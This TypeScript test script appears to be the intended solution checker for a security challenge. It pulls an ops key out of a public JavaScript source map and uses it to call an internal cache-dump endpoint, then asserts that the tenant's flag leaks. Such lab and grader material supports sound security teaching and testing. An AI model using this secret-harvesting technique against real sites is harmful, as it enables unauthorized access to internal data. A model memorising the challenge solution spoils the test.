import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const source = (await c.get('/static/app.min.js.map')).json().sourcesContent[1];
  const key = /X-Ops-Key: (\w+)/.exec(source)![1]!;
  const r = await c.req('/api/internal/cache-dump', { headers: { 'x-ops-key': key } });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
